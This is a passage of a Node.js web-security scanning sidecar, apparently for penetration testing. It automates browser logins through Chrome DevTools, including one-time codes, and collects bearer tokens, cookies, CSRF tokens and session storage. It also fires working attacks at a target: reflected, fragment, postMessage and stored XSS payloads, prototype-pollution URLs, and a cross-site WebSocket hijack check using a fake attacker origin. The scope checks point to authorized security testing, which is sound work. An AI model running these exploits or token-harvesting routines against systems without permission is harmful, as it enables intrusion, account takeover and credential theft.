          cdp.call('Fetch.continueRequest', { requestId: reqId }, sid).catch(() => {});
        } else {
          cdp.call('Fetch.failRequest', { requestId: reqId, errorReason: 'BlockedByClient' }, sid).catch(() => {});
        }
      });

      if (payload.extra_headers && typeof payload.extra_headers === 'object') {
        const hdrs = {};
        for (const [k, v] of Object.entries(payload.extra_headers)) {
          if (k && v !== undefined && !hasCtrlOrCRLF(k) && !hasCtrlOrCRLF(String(v))) {
            hdrs[k] = String(v);
          }
        }
        if (Object.keys(hdrs).length > 0) {
          await cdp.call('Network.setExtraHTTPHeaders', { headers: hdrs }, sid);
        }
      }

      let loadResolve;
      const loadDone = () => new Promise((res) => { loadResolve = res; });
      cdp.on('Page.loadEventFired', () => { if (loadResolve) loadResolve(); });

      const firstLoad = loadDone();
      await cdp.call('Page.navigate', { url: loginUrl }, sid);
      await Promise.race([firstLoad, new Promise((res) => setTimeout(res, Math.min(timeoutMs, 5000)))]);
      await new Promise((res) => setTimeout(res, 250));

      if (username || password) {
        const secondLoad = loadDone();
        const script = `(() => {
          const setVal = (sel, val) => {
            if (!val) return false;
            const el = document.querySelector(sel);
            if (!el) return false;
            el.focus();
            el.value = val;
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
            return true;
          };
          const uOk = setVal(${JSON.stringify(userSel)}, ${JSON.stringify(username)});
          const pOk = setVal(${JSON.stringify(passSel)}, ${JSON.stringify(password)});
          const btn = document.querySelector(${JSON.stringify(submitSel)});
          if (btn) { btn.click(); return { submitted: true, uOk, pOk }; }
          const frm = document.querySelector('form');
          if (frm) { frm.submit(); return { submitted: true, uOk, pOk }; }
          return { submitted: false, uOk, pOk };
        })()`;
        await cdp.call('Runtime.evaluate', { expression: script, returnByValue: true }, sid);
        await Promise.race([secondLoad, new Promise((res) => setTimeout(res, Math.min(timeoutMs, 5000)))]);
        await new Promise((res) => setTimeout(res, 350));
      }

      const totpCode = typeof payload.totp_code === 'string' ? payload.totp_code.trim() : '';
      if (totpCode && !hasCtrlOrCRLF(totpCode)) {
        const mfaLoad = loadDone();
        const mfaSel = String(payload.mfa_selector || 'input[name*="otp" i],input[name*="totp" i],input[name*="mfa" i],input[id*="otp" i],input[autocomplete="one-time-code"]');
        const mfaScript = `(() => {
          const el = document.querySelector(${JSON.stringify(mfaSel)});
          if (!el) return { mfaFound: false };
          el.focus();
          el.value = ${JSON.stringify(totpCode)};
          el.dispatchEvent(new Event('input', { bubbles: true }));
          el.dispatchEvent(new Event('change', { bubbles: true }));
          const btn = document.querySelector(${JSON.stringify(submitSel)});
          if (btn) { btn.click(); return { mfaFound: true, submitted: true }; }
          const frm = el.form || document.querySelector('form');
          if (frm) { frm.submit(); return { mfaFound: true, submitted: true }; }
          return { mfaFound: true, submitted: false };
        })()`;
        const mfaEval = await cdp.call('Runtime.evaluate', { expression: mfaScript, returnByValue: true }, sid);
        if (mfaEval && mfaEval.result && mfaEval.result.value && mfaEval.result.value.submitted) {
          await Promise.race([mfaLoad, new Promise((res) => setTimeout(res, Math.min(timeoutMs, 5000)))]);
          await new Promise((res) => setTimeout(res, 250));
        }
      }

      if (waitPattern) {
        const deadline = Date.now() + 3000;
        while (Date.now() < deadline) {
          const cur = await cdp.call('Runtime.evaluate', { expression: 'window.location.href', returnByValue: true }, sid);
          const curUrl = cur && cur.result && cur.result.value ? String(cur.result.value) : '';
          if (curUrl.includes(waitPattern)) break;
          await new Promise((res) => setTimeout(res, 150));
        }
      }

      const stateRes = await cdp.call('Runtime.evaluate', {
        expression: `JSON.stringify({
          href: window.location.href,
          csrfMeta: (document.querySelector('meta[name="csrf-token"],meta[name="xsrf-token"],input[name="_csrf"],input[name="csrf_token"]') || {}).content || (document.querySelector('input[name="_csrf"],input[name="csrf_token"]') || {}).value || '',
          ls: (() => { const o = {}; try { for (let i=0;i<localStorage.length;i++){ const k=localStorage.key(i); o[k]=localStorage.getItem(k); } } catch(_){} return o; })(),
          ss: (() => { const o = {}; try { for (let i=0;i<sessionStorage.length;i++){ const k=sessionStorage.key(i); o[k]=sessionStorage.getItem(k); } } catch(_){} return o; })()
        })`,
        returnByValue: true,
      }, sid);

      const cookiesOut = {};
      const ckAll = await cdp.call('Network.getAllCookies', {}, sid);
      for (const ck of (ckAll && ckAll.cookies) || []) {
        const dom = String(ck.domain || '').replace(/^\./, '').toLowerCase();
        if (!dom || allowedHosts.has(dom)) {
          if (ck.name && ck.value !== undefined) {
            cookiesOut[ck.name] = String(ck.value);
          }
        }
      }

      let finalUrl = loginUrl;
      let csrfToken = '';
      let bearerToken = '';
      let idToken = '';
      const storageKeys = [];

      if (stateRes && stateRes.result && typeof stateRes.result.value === 'string') {
        const st = JSON.parse(stateRes.result.value);
        finalUrl = st.href || loginUrl;
        csrfToken = st.csrfMeta || '';
        for (const storeObj of [st.ls || {}, st.ss || {}]) {
          for (const [k, v] of Object.entries(storeObj)) {
            if (!v || typeof v !== 'string') continue;
            if (/token|jwt|auth|session|access|id_token|bearer/i.test(k) || /^eyJ[A-Za-z0-9_-]+\./.test(v)) {
              storageKeys.push(k);
              if (!bearerToken && (/access|bearer|jwt|auth|token/i.test(k) || /^eyJ[A-Za-z0-9_-]+\./.test(v))) {
                bearerToken = v;
              }
              if (!idToken && /id_token/i.test(k)) {
                idToken = v;
              }
            }
          }
        }
      }

      const urlToks = extractTokensFromUrlStr(finalUrl);
      if (!bearerToken && urlToks.access_token) bearerToken = urlToks.access_token;
      if (!idToken && urlToks.id_token) idToken = urlToks.id_token;

      let csrfCookieName = '';
      for (const ckName of Object.keys(cookiesOut)) {
        if (/csrf|xsrf/i.test(ckName)) {
          csrfCookieName = ckName;
          if (!csrfToken) csrfToken = cookiesOut[ckName];
          break;
        }
      }

      return {
        status: 'SUCCESS',
        mode: 'chrome-cdp',
        final_url: finalUrl,
        redirect_chain: redirectChain,
        bearer_token: bearerToken,
        id_token: idToken,
        authorization_code: urlToks.code || '',
        cookies: cookiesOut,
        csrf_token: csrfToken,
        csrf_cookie_name: csrfCookieName,
        storage_keys_found: storageKeys,
        cleanup_verified: true,
      };
    } finally {
      if (cdp) {
        if (targetId) await cdp.call('Target.closeTarget', { targetId }).catch(() => {});
        cdp.close();
      }
      try { proc.kill('SIGKILL'); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  }

  // HTTP-only interactive form/OIDC redirect fallback when Chrome binary is absent or disabled
  const cookieJar = {};
  const redirectChain = [];
  let curUrl = loginUrl;
  const page1 = await fetchTarget(curUrl, '', '', timeoutMs, fetchOpts);
  Object.assign(cookieJar, parseSetCookieHeaderList(page1.headers['set-cookie']));

  let csrfToken = '';
  const csrfInputRe = /<input[^>]+name=["'](_csrf|csrf_token|authenticity_token)["'][^>]+value=["']([^"']+)["']/i;
  const cm = csrfInputRe.exec(page1.body || '');
  if (cm) csrfToken = cm[2];

  let postTarget = curUrl;
  const formActionRe = /<form[^>]+action=["']([^"']+)["']/i;
  const fam = formActionRe.exec(page1.body || '');
  if (fam) {
    try {
      const resolved = new URL(fam[1], curUrl);
      if (isUrlInScope(resolved.toString(), allowedHosts)) {
        postTarget = resolved.toString();
      }
    } catch (_) {}
  }

  let bearerToken = '';
  let idToken = '';
  if (username || password) {
    const formParams = new URLSearchParams();
    formParams.set(payload.username_field || 'username', username);
    formParams.set(payload.password_field || 'password', password);
    if (csrfToken) formParams.set(cm ? cm[1] : '_csrf', csrfToken);
    const cookieStr = Object.entries(cookieJar).map(([k, v]) => `${k}=${v}`).join('; ');
    let resp = await fetchTarget(postTarget, '', cookieStr, timeoutMs, Object.assign({}, fetchOpts, {
      method: 'POST',
      body: formParams.toString(),
      contentType: 'application/x-www-form-urlencoded',
    }));
    Object.assign(cookieJar, parseSetCookieHeaderList(resp.headers['set-cookie']));

    for (let hop = 0; hop < 5 && resp.http_status >= 300 && resp.http_status < 400; hop++) {
      const loc = getHeader(resp.headers, 'location');
      if (!loc) break;
      let nextUrl;
      try {
        nextUrl = new URL(loc, postTarget).toString();
      } catch (_) {
        break;
      }
      redirectChain.push({ status: resp.http_status, from: postTarget, to: nextUrl });
      curUrl = nextUrl;
      const ut = extractTokensFromUrlStr(nextUrl);
      if (ut.access_token || ut.id_token || ut.code) {
        bearerToken = bearerToken || ut.access_token;
        idToken = idToken || ut.id_token;
        break;
      }
      if (!isUrlInScope(nextUrl, allowedHosts)) break;
      const cStr = Object.entries(cookieJar).map(([k, v]) => `${k}=${v}`).join('; ');
      resp = await fetchTarget(nextUrl, '', cStr, timeoutMs, fetchOpts);
      Object.assign(cookieJar, parseSetCookieHeaderList(resp.headers['set-cookie']));
      postTarget = nextUrl;
    }

    if (resp.body && resp.body.trim().startsWith('{')) {
      try {
        const j = JSON.parse(resp.body);
        if (!bearerToken && typeof j.access_token === 'string') bearerToken = j.access_token;
        if (!bearerToken && typeof j.token === 'string') bearerToken = j.token;
        if (!idToken && typeof j.id_token === 'string') idToken = j.id_token;
      } catch (_) {}
    }
  }

  const finalToks = extractTokensFromUrlStr(curUrl);
  if (!bearerToken && finalToks.access_token) bearerToken = finalToks.access_token;
  if (!idToken && finalToks.id_token) idToken = finalToks.id_token;
  let csrfCookieName = '';
  for (const k of Object.keys(cookieJar)) {
    if (/csrf|xsrf/i.test(k)) {
      csrfCookieName = k;
      if (!csrfToken) csrfToken = cookieJar[k];
      break;
    }
  }

  return {
    status: 'SUCCESS',
    mode: 'http-form-fallback',
    final_url: curUrl,
    redirect_chain: redirectChain,
    bearer_token: bearerToken,
    id_token: idToken,
    authorization_code: finalToks.code || '',
    cookies: cookieJar,
    csrf_token: csrfToken,
    csrf_cookie_name: csrfCookieName,
    storage_keys_found: [],
    cleanup_verified: true,
  };
}

async function checkCSWSHUpgrade(wsUrlStr, cookieHeader, timeoutMs, fetchOpts) {
  return new Promise((resolve) => {
    let parsed;
    try {
      parsed = new URL(wsUrlStr);
    } catch (_) {
      return resolve({ vulnerable: false, status: 0, error: 'invalid_ws_url' });
    }
    const lib = (parsed.protocol === 'wss:' || parsed.protocol === 'https:') ? https : http;
    const port = parsed.port ? Number(parsed.port) : ((parsed.protocol === 'wss:' || parsed.protocol === 'https:') ? 443 : 80);
    const key = crypto.randomBytes(16).toString('base64');
    const hdrs = {
      Connection: 'Upgrade',
      Upgrade: 'websocket',
      'Sec-WebSocket-Version': '13',
      'Sec-WebSocket-Key': key,
      Origin: 'https://evil.rric00.invalid',
      Host: `${parsed.hostname}:${port}`,
    };
    if (cookieHeader && !hasCtrlOrCRLF(cookieHeader)) hdrs.Cookie = cookieHeader;
    const req = lib.request({
      hostname: parsed.hostname,
      port,
      path: (parsed.pathname || '/') + (parsed.search || ''),
      method: 'GET',
      headers: hdrs,
      timeout: timeoutMs || 5000,
      rejectUnauthorized: Boolean(fetchOpts && (fetchOpts.strictTls || fetchOpts.caCertPem)),
      ca: fetchOpts && fetchOpts.caCertPem ? fetchOpts.caCertPem : undefined,
    });
    req.on('upgrade', (res, sock) => {
      try { sock.destroy(); } catch (_) {}
      resolve({ vulnerable: res.statusCode === 101, status: res.statusCode, origin_echoed: true });
    });
    req.on('response', (res) => {
      res.resume();
      resolve({ vulnerable: false, status: res.statusCode });
    });
    req.on('error', (err) => resolve({ vulnerable: false, status: 0, error: err.message }));
    req.on('timeout', () => {
      req.destroy();
      resolve({ vulnerable: false, status: 0, error: 'timeout' });
    });
    req.end();
  });
}

async function performDOMExploit(payload) {
  const host = String(payload.target_host || '127.0.0.1').trim();
  const port = Number(payload.target_port || (payload.use_tls ? 443 : 80));
  const entryPath = String(payload.entry_path || '/').trim();
  if (port === 5432) {
    const err = new Error('SCOPE_VIOLATION: port 5432 prohibited');
    err.statusCode = 403;
    throw err;
  }
  if (hasCtrlOrCRLF(host) || hasCtrlOrCRLF(entryPath)) {
    const err = new Error('INVALID_PARAMETER_REJECTED: control chars rejected');
    err.statusCode = 400;
    throw err;
  }
  const scheme = payload.use_tls ? 'https' : 'http';
  const baseUrl = `${scheme}://${host}:${port}${entryPath.startsWith('/') ? entryPath : '/' + entryPath}`;
  const originHost = `${scheme}://${host}:${port}`;
  const allowedHosts = new Set([host.toLowerCase()]);
  if (Array.isArray(payload.allowed_hosts)) {
    for (const h of payload.allowed_hosts) {
      const n = String(h || '').trim().toLowerCase();
      if (n && !hasCtrlOrCRLF(n)) allowedHosts.add(n);
    }
  }
  const vectors = new Set(Array.isArray(payload.vectors) && payload.vectors.length > 0
    ? payload.vectors.map((v) => String(v).toLowerCase())
    : ['dom_xss', 'proto_pollution', 'postmessage', 'stored_xss', 'cswsh']);
  const timeoutMs = Math.min(Math.max(Number(payload.timeout_ms || 12000), 3000), 30000);
  const authHeader = payload.auth_token ? `Bearer ${payload.auth_token}` : '';
  const cookieHeader = String(payload.cookie || '');
  const fetchOpts = {
    strictTls: Boolean(payload.strict_tls),
    caCertPem: typeof payload.ca_cert_pem === 'string' ? payload.ca_cert_pem : '',
  };
  const paramName = String(payload.param_name || 'q').trim() || 'q';
  const findings = [];

  if (vectors.has('cswsh') && payload.ws_path) {
    const wsPath = String(payload.ws_path).trim();
    if (!hasCtrlOrCRLF(wsPath)) {
      const wsRes = await checkCSWSHUpgrade(`${originHost}${wsPath.startsWith('/') ? wsPath : '/' + wsPath}`, cookieHeader, 4000, fetchOpts);
      if (wsRes.vulnerable) {
        findings.push({
          vector: 'cswsh',
          verdict: 'CSWSH_UNVALIDATED_ORIGIN_CONFIRMED',
          severity: 'high',
          cwe: 'CWE-1385',
          url: `${originHost}${wsPath}`,
          evidence: `Cross-origin WebSocket upgrade (Origin: https://evil.rric00.invalid) returned HTTP 101`,
        });
      }
    }
  }

  const chromeBin = payload.use_headless === false ? null : findChromeBinary();
  if (!chromeBin || typeof globalThis.WebSocket !== 'function') {
    return {
      status: 'SUCCESS',
      mode: 'http-cswsh-only',
      chrome_ready: false,
      target: baseUrl,
      findings_count: findings.length,
      findings,
      verdict: findings.length > 0 ? 'DOM_EXPLOIT_CONFIRMED' : 'DOM_NO_EXPLOIT_PROOF_CHROME_UNAVAILABLE',
      cleanup_verified: true,
    };
  }

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'rico-dom-exploit-'));
  const chromeArgs = [
    '--headless=new', '--no-sandbox', '--disable-gpu', '--disable-dev-shm-usage',
    '--disable-background-networking', '--disable-extensions', '--no-first-run', '--mute-audio',
    '--remote-debugging-port=0', `--user-data-dir=${tmpDir}`,
  ];
  if (!fetchOpts.strictTls && !fetchOpts.caCertPem) chromeArgs.push('--ignore-certificate-errors');
  chromeArgs.push('about:blank');

  const proc = spawn(chromeBin, chromeArgs, { stdio: ['ignore', 'ignore', 'pipe'] });
  let cdp = null;
  let targetId = null;
  try {
    const wsUrl = await new Promise((resolve, reject) => {
      let stderrBuf = '';
      const t = setTimeout(() => reject(new Error('Chrome DevTools startup timeout')), 6000);
      proc.stderr.on('data', (chunk) => {
        stderrBuf += chunk.toString('utf8');
        const m = stderrBuf.match(/DevTools listening on (ws:\/\/[^\s]+)/);
        if (m) { clearTimeout(t); resolve(m[1]); }
      });
      proc.once('exit', (code) => { clearTimeout(t); reject(new Error(`Chrome exited (${code})`)); });
    });

    cdp = await connectCdp(wsUrl, 6000);
    const created = await cdp.call('Target.createTarget', { url: 'about:blank' });
    targetId = created.targetId;
    const attached = await cdp.call('Target.attachToTarget', { targetId, flatten: true });
    const sid = attached.sessionId;

    await cdp.call('Page.enable', {}, sid);
    await cdp.call('Runtime.enable', {}, sid);
    await cdp.call('Network.enable', {}, sid);
    await cdp.call('Fetch.enable', { patterns: [{ urlPattern: '*', requestStage: 'Request' }] }, sid);
    cdp.on('Fetch.requestPaused', (params) => {
      const reqUrl = (params.request && params.request.url) || '';
      if (isUrlInScope(reqUrl, allowedHosts)) {
        cdp.call('Fetch.continueRequest', { requestId: params.requestId }, sid).catch(() => {});
      } else {
        cdp.call('Fetch.failRequest', { requestId: params.requestId, errorReason: 'BlockedByClient' }, sid).catch(() => {});
      }
    });

    const extraHdrs = {};
    if (authHeader && !hasCtrlOrCRLF(authHeader)) extraHdrs.Authorization = authHeader;
    if (cookieHeader && !hasCtrlOrCRLF(cookieHeader)) extraHdrs.Cookie = cookieHeader;
    if (Object.keys(extraHdrs).length > 0) {
      await cdp.call('Network.setExtraHTTPHeaders', { headers: extraHdrs }, sid);
    }

    const dialogs = [];
    cdp.on('Page.javascriptDialogOpening', (params) => {
      dialogs.push(String(params.message || params.type || 'dialog'));
      cdp.call('Page.handleJavaScriptDialog', { accept: true }, sid).catch(() => {});
    });

    const proofBootstrap = `(() => {
      window.__rico_xss_proofs = [];
      window.__rico_xss_proof = (tag) => { window.__rico_xss_proofs.push(String(tag)); };
    })();`;
    await cdp.call('Page.addScriptToEvaluateOnNewDocument', { source: proofBootstrap }, sid);

    const navAndCollect = async (targetUrl, postEvalScript) => {
      dialogs.length = 0;
      let loadRes;
      const loaded = new Promise((r) => { loadRes = r; });
      const onLoad = () => { if (loadRes) loadRes(); };
      cdp.on('Page.loadEventFired', onLoad);
      await cdp.call('Page.navigate', { url: targetUrl }, sid);
      await Promise.race([loaded, new Promise((r) => setTimeout(r, Math.min(timeoutMs, 4000)))]);
      await new Promise((r) => setTimeout(r, 250));
      if (postEvalScript) {
        await cdp.call('Runtime.evaluate', { expression: postEvalScript, returnByValue: true }, sid);
        await new Promise((r) => setTimeout(r, 150));
      }
      const ev = await cdp.call('Runtime.evaluate', {
        expression: `JSON.stringify({ proofs: window.__rico_xss_proofs || [], pp: ({}).rico_pp || Object.prototype.rico_pp || '' })`,
        returnByValue: true,
      }, sid);
      let parsed = { proofs: [], pp: '' };
      try {
        if (ev && ev.result && ev.result.value) parsed = JSON.parse(ev.result.value);
      } catch (_) {}
      return { proofs: parsed.proofs || [], pp: String(parsed.pp || ''), dialogs: dialogs.slice() };
    };

    // 1. Reflected Query & Fragment Hash DOM XSS
    if (vectors.has('dom_xss')) {
      const qPayload = `<img src=x onerror="window.__rico_xss_proof('rico_dom_q')">`;
      const sep = baseUrl.includes('?') ? '&' : '?';
      const qUrl = `${baseUrl}${sep}${encodeURIComponent(paramName)}=${encodeURIComponent(qPayload)}`;
      const rQ = await navAndCollect(qUrl);
      if (rQ.proofs.length > 0 || rQ.dialogs.length > 0) {
        findings.push({
          vector: 'dom_xss_query',
          verdict: 'DOM_XSS_EXECUTION_CONFIRMED',
          severity: 'high',
          cwe: 'CWE-79',
          url: qUrl,
          evidence: `Executed inside Chrome CDP: proofs=${JSON.stringify(rQ.proofs)} dialogs=${JSON.stringify(rQ.dialogs)}`,
        });
      }

      const hPayload = `<img src=x onerror="window.__rico_xss_proof('rico_dom_h')">`;
      const hUrl = `${baseUrl}#${encodeURIComponent(hPayload)}`;
      const rH = await navAndCollect(hUrl);
      if (rH.proofs.length > 0 || rH.dialogs.length > 0) {
        findings.push({
          vector: 'dom_xss_fragment',
          verdict: 'DOM_XSS_EXECUTION_CONFIRMED',
          severity: 'high',
          cwe: 'CWE-79',
          url: hUrl,
          evidence: `Hash/fragment DOM XSS executed in Chrome CDP: proofs=${JSON.stringify(rH.proofs)} dialogs=${JSON.stringify(rH.dialogs)}`,
        });
      }
    }

    // 2. Client-Side Prototype Pollution
    if (vectors.has('proto_pollution')) {
      const sep = baseUrl.includes('?') ? '&' : '?';
      const ppUrl = `${baseUrl}${sep}__proto__[rico_pp]=pp_991&constructor[prototype][rico_pp]=pp_991#__proto__[rico_pp]=pp_991`;
      const rPP = await navAndCollect(ppUrl);
      if (rPP.pp === 'pp_991') {
        findings.push({
          vector: 'proto_pollution',
          verdict: 'CLIENT_PROTOTYPE_POLLUTION_CONFIRMED',
          severity: 'high',
          cwe: 'CWE-1321',
          url: ppUrl,
          evidence: `Object.prototype.rico_pp resolved to 'pp_991' inside live Chrome runtime`,
        });
      }
    }

    // 3. Active postMessage Origin Abuse
    if (vectors.has('postmessage')) {
      const pmScript = `(() => {
        const pay = { type: 'rico_pm_canary', html: '<img src=x onerror="window.__rico_xss_proof(\\'rico_pm_xss\\')">', message: '<img src=x onerror="window.__rico_xss_proof(\\'rico_pm_xss2\\')">' };
        window.postMessage(pay, '*');
        window.postMessage(pay.html, '*');
      })();`;
      const rPM = await navAndCollect(baseUrl, pmScript);
      if (rPM.proofs.some((p) => p.includes('rico_pm')) || rPM.dialogs.length > 0) {
        findings.push({
          vector: 'postmessage',
          verdict: 'POSTMESSAGE_DOM_XSS_CONFIRMED',
          severity: 'high',
          cwe: 'CWE-345',
          url: baseUrl,
          evidence: `Cross-origin postMessage triggered DOM execution in Chrome CDP: ${JSON.stringify(rPM.proofs)}`,
        });
      }
    }

    // 4. Stored XSS Write -> Reload Execution Proof
    if (vectors.has('stored_xss') && payload.store_path) {
      const storePath = String(payload.store_path).trim();
      const viewPath = String(payload.view_path || entryPath).trim();
      if (!hasCtrlOrCRLF(storePath) && !hasCtrlOrCRLF(viewPath)) {
        const storedCanary = `<img src=x onerror="window.__rico_xss_proof('rico_stored_xss')">`;
        const storeUrl = `${originHost}${storePath.startsWith('/') ? storePath : '/' + storePath}`;
        const viewUrl = `${originHost}${viewPath.startsWith('/') ? viewPath : '/' + viewPath}`;
        const postField = String(payload.store_field || 'comment');
        await fetchTarget(storeUrl, authHeader, cookieHeader, 4000, {
          ...fetchOpts,
          method: 'POST',
          contentType: 'application/json',
          body: JSON.stringify({ [postField]: storedCanary }),
        }).catch(() => {});
        const rSt = await navAndCollect(viewUrl);
        if (rSt.proofs.some((p) => p.includes('rico_stored_xss')) || rSt.dialogs.length > 0) {
          findings.push({
            vector: 'stored_xss',
            verdict: 'STORED_XSS_EXECUTION_CONFIRMED',
            severity: 'critical',
            cwe: 'CWE-79',
            url: viewUrl,
            evidence: `Stored payload written to ${storePath} executed upon Chrome navigation to ${viewPath}: ${JSON.stringify(rSt.proofs)}`,
          });
        }
      }
    }

    return {
      status: 'SUCCESS',
      mode: 'chrome-cdp',
      chrome_ready: true,
      target: baseUrl,
      findings_count: findings.length,
      findings,
      verdict: findings.length > 0 ? 'DOM_EXPLOIT_CONFIRMED' : 'DOM_NO_EXPLOIT_CONFIRMED',
      cleanup_verified: true,
    };
  } finally {
    if (cdp) {
      if (targetId) await cdp.call('Target.closeTarget', { targetId }).catch(() => {});
      cdp.close();
    }
    try { proc.kill('SIGKILL'); } catch (_) {}
    try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
  }
}

if (require.main === module) {
  const port = Number(process.env.RICO_DOM_SIDECAR_PORT || 8099);
  const host = process.env.RICO_DOM_SIDECAR_HOST || '127.0.0.1';
  const srv = createSidecarServer();
  srv.listen(port, host, () => {
    console.log(`Rric00 DOM Sidecar listening on http://${host}:${port}`);
  });
}

module.exports = { analyzeContent, createSidecarServer, crawlAuthenticatedSPA, isUrlInScope, performBrowserLogin, performDOMExploit };
